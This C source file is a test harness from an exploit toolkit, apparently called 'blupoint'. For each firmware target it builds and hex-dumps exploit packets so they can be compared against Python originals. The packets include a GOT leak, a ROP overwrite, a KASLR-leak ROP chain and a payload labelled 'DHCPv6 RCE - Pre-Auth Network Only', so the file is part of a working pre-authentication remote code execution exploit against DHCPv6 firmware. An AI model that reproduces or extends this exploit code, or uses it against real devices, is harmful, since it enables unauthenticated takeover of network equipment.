/* Host parity dumper: emit the exact bytes the portable core produces, for each
 * firmware named on argv, as "<fw> <artifact> <hex>" lines. Compared against
 * ref_dump.py (the Python originals) by parity.py.
 *
 * Build (host): cc -I../components/blupoint dump_core.c \
 *     ../components/blupoint/bp_*.c -o dump_core
 */
#include <stdio.h>
#include <string.h>
#include "bp_fw.h"
#include "bp_packets.h"
#include "bp_rop.h"
#include "bp_kaslr.h"

/* Fixed, deterministic test inputs shared with ref_dump.py. */
static const uint8_t CID[14] = {0x00,0x01,0x00,0x01,0x11,0x22,0x33,0x44,
                                0x55,0x66,0x77,0x88,0x99,0xAA};
static const uint8_t IAID[4] = {0x00,0x00,0x00,0x01};
static const uint8_t TXID[3] = {0xAB,0xCD,0xEF};
static const uint8_t TXID0[3] = {0x00,0x00,0x00};
#define TEST_N  0x801000000ULL
#define TEST_LC 0x810000000ULL
#define TEST_LK 0x820000000ULL

static void emit(const char *fw, const char *name, const uint8_t *p, size_t n) {
    printf("%s %s ", fw, name);
    for (size_t i = 0; i < n; i++) printf("%02x", p[i]);
    printf("\n");
}

static void dump_fw(const char *fw) {
    bp_fw_t f;
    if (bp_fw_bind(&f, fw) != 0) { fprintf(stderr, "bind fail %s\n", fw); return; }
    uint64_t BUF = TEST_N + f.sn->buf_recv;

    bp_buf b;

    bp_buf_init(&b);
    bp_craft_oob_advertise(&b, TXID, CID, sizeof(CID), IAID);
    emit(fw, "oob_advertise", b.data, b.len); bp_buf_free(&b);

    bp_buf_init(&b);
    bp_craft_short_reply(&b, TXID, CID, sizeof(CID), IAID, 1);
    emit(fw, "short_reply", b.data, b.len); bp_buf_free(&b);

    bp_gotleak_t info;
    bp_buf_init(&b);
    bp_craft_got_leak_direct(&b, &f, TEST_N, TXID, CID, sizeof(CID), IAID, &info);
    emit(fw, "got_leak_direct", b.data, b.len); bp_buf_free(&b);

    bp_buf_init(&b);
    bp_craft_rop_overwrite(&b, &f, TEST_N, TEST_LC, TEST_LK, 0,
                           info.timer2_cb_off, info.timer2_arg_off,
                           TXID0, CID, sizeof(CID), IAID, &info);
    emit(fw, "rop_overwrite", b.data, b.len); bp_buf_free(&b);

    bp_buf_init(&b);
    bp_craft_exploit_notif(&b, &f, TEST_N, TXID, CID, sizeof(CID), IAID,
                           "DHCPv6 RCE - Pre-Auth Network Only");
    emit(fw, "exploit_notif", b.data, b.len); bp_buf_free(&b);

    /* KASLR leak chain + wrapped form. */
    bp_rop r;
    bp_rop_init(&r, &f, TEST_N, TEST_LC, TEST_LK, BUF + 0x50, BP_ROP_DEFAULT_FD);
    bp_kaslr_build(&r, BUF + 0x1000, BUF + 0x40000);
    size_t clen; const uint8_t *chain = bp_rop_build(&r, 0, &clen);
    emit(fw, "kaslr_chain", chain, clen);
    static uint8_t wrapped[0x20000];
    size_t wlen = bp_wrap(wrapped, sizeof(wrapped), chain, clen, BUF);
    emit(fw, "kaslr_wrapped", wrapped, wlen);
    bp_rop_free(&r);
}

int main(int argc, char **argv) {
    uint8_t rtm[0x1EF];
    bp_rtm_get(rtm);
    emit("-", "rtm_get", rtm, sizeof(rtm));
    for (int i = 1; i < argc; i++) dump_fw(argv[i]);
    return 0;
}
